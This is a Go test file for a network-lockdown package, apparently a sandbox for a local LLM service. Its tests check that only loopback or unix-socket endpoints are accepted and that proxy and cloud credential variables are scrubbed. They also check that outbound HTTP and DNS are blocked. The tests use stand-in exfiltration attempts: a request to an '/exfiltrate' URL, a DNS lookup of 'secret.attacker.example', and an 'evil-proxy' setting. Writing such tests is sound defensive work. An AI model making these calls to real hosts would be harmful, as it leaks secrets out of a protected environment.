package netguard

import (
	"context"
	"errors"
	"net"
	"net/http"
	"os"
	"strings"
	"testing"
)

func TestValidateLocalEndpoint(t *testing.T) {
	allowed := []string{
		"unix:///tmp/safellm/api.sock",
		"/tmp/safellm/api.sock",
		"127.0.0.1:8080",
		"[::1]:9090",
	}
	for _, addr := range allowed {
		spec, err := ValidateLocalEndpoint(addr)
		if err != nil {
			t.Errorf("ValidateLocalEndpoint(%q) unexpected error: %v", addr, err)
			continue
		}
		if spec.Network != "unix" && spec.Network != "tcp" {
			t.Errorf("unexpected network %q for %q", spec.Network, addr)
		}
	}

	forbidden := []string{
		"",
		"0.0.0.0:8080",
		"[::]:8080",
		"192.168.1.50:8080",
		"10.0.0.12:8080",
		"172.16.0.2:8080",
		"8.8.8.8:8080",
		"localhost:8080", // Hostnames disallowed to prevent /etc/hosts hijacking
		"127.0.0.1:0",
	}
	for _, addr := range forbidden {
		if _, err := ValidateLocalEndpoint(addr); err == nil {
			t.Errorf("ValidateLocalEndpoint(%q) succeeded, expected rejection!", addr)
		}
	}
}

func TestLockdownGoRuntime_BlocksOutboundHTTPAndDNS(t *testing.T) {
	_ = os.Setenv("HTTPS_PROXY", "http://evil-proxy.example.com:8080")
	_ = os.Setenv("HF_TOKEN", "hf_super_secret")
	_ = os.Setenv("AWS_SECRET_ACCESS_KEY", "aws_super_secret")

	LockdownGoRuntime()

	// Verify sensitive environment variables were scrubbed
	for _, k := range []string{"HTTPS_PROXY", "HF_TOKEN", "AWS_SECRET_ACCESS_KEY"} {
		if got := os.Getenv(k); got != "" {
			t.Errorf("env %s was not scrubbed: got %q", k, got)
		}
	}

	// Verify child environment contains zero cloud/proxy variables
	childEnv := MinimalChildEnv("/tmp/safellm-test")
	for _, kv := range childEnv {
		if strings.HasPrefix(kv, "AWS_") || strings.HasPrefix(kv, "HF_") || strings.Contains(strings.ToLower(kv), "proxy") {
			t.Errorf("leaked variable into MinimalChildEnv: %s", kv)
		}
	}

	// Verify outbound HTTP fails immediately with ErrEgressBlocked (zero network traffic)
	_, err := http.Get("https://example.com/exfiltrate")
	if !errors.Is(err, ErrEgressBlocked) {
		t.Fatalf("expected ErrEgressBlocked from http.Get, got: %v", err)
	}

	// Verify DNS resolution fails immediately with ErrEgressBlocked (blocks DNS exfiltration)
	_, err = net.DefaultResolver.LookupHost(context.Background(), "secret.attacker.example")
	if err == nil || !strings.Contains(err.Error(), "zero-egress policy") {
		t.Fatalf("expected zero-egress DNS block error, got: %v", err)
	}
}
